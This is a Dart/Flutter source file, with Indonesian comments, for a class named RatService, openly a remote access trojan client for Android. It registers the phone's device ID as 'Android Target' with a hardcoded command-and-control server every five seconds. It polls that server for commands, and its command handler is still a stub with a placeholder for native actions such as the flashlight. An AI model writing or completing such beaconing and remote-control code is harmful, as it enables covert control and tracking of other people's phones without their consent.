import 'dart:async';
import 'package:http/http.dart' as http;
import 'dart:convert';
import 'package:device_info_plus/device_info_plus.dart';

class RatService {
  Timer? _timer;
  // IP SUDAH DISESUAIKAN DENGAN TERMUX LU
  final String c2Url = 'http://192.168.11.116:3000'; 
  String _deviceId = 'unknown';

  void start() async {
    final deviceInfo = DeviceInfoPlugin();
    final androidInfo = await deviceInfo.androidInfo;
    _deviceId = androidInfo.id; // ID unik HP

    // Loop tiap 5 detik untuk lapor ke server & cek perintah
    _timer = Timer.periodic(const Duration(seconds: 5), (timer) async {
      await _register();
      await _checkCommand();
    });
  }

  Future<void> _register() async {
    try {
      await http.post(
        Uri.parse('$c2Url/register'),
        headers: {'Content-Type': 'application/json'},
        body: jsonEncode({'id': _deviceId, 'model': 'Android Target'}),
      );
    } catch (e) {
      // Abaikan error koneksi
    }
  }

  Future<void> _checkCommand() async {
    try {
      final response = await http.get(Uri.parse('$c2Url/get-command/$_deviceId'));
      if (response.statusCode == 200) {
        final data = jsonDecode(response.body);
        if (data['action'] != 'none') {
          _executeCommand(data['action'], data['state']);
        }
      }
    } catch (e) {
      // Abaikan error koneksi
    }
  }

  void _executeCommand(String action, bool state) {
    // Catat log ke terminal (bisa dilihat di Logcat)
    print("Perintah diterima dari server: $action - State: $state");
    
    // Di sini tempat lu naruh logika asli Android (Native Code) nanti
    // Contoh: if (action == 'flash' && state == true) { /* Nyalakan Flash */ }
  }

  void stop() {
    _timer?.cancel();
  }
}
